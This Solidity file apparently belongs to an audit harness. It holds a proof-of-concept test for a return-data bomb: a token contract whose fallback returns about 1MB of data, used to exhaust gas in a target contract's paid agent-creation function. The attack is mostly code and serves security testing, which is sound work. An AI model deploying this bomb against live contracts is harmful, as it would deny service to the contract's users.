// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract ReturnBombToken_9110_L07_r2 {
    fallback() external {
        assembly {
            return(0, 1000000)
        }
    }
}

contract Exploit_9110_L07_r2 is ExhibitHarness {
    function _setup(address attacker) private returns (address) {
        vm.prank(attacker);
        ReturnBombToken_9110_L07_r2 bomb = new ReturnBombToken_9110_L07_r2();
        blueprint.addPaymentAddress(address(bomb));
        blueprint.setCreateAgentTokenCost(address(bomb), 100e18);
        return address(bomb);
    }

    function _tryCreate(address attacker, address token, bytes32 pid)
        private
        returns (bool ok)
    {
        vm.prank(attacker);
        try blueprint.createAgentWithToken{gas: 300000}(
            pid, "proposal", address(0), "https://example.com", token
        ) returns (bytes32) {
            ok = true;
        } catch {
            ok = false;
        }
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xA77);
        _attacker(attacker);

        address bomb = _setup(attacker);

        // Whitelist path passes address(0) as token (no payment), so the bomb
        // cannot be injected there. Closest realistic variant: the paid flow
        // createAgentWithToken with an attacker-supplied token whose
        // transferFrom returns ~1MB of returndata. Under a normal transaction
        // gas limit the returndata copy + memory expansion exhausts the gas.
        bytes32 pid = keccak256("return-bomb-test");
        bool ok = _tryCreate(attacker, bomb, pid);

        assertFalse(ok, "return-data bomb did not OOG the paid agent-creation flow");
    }
}

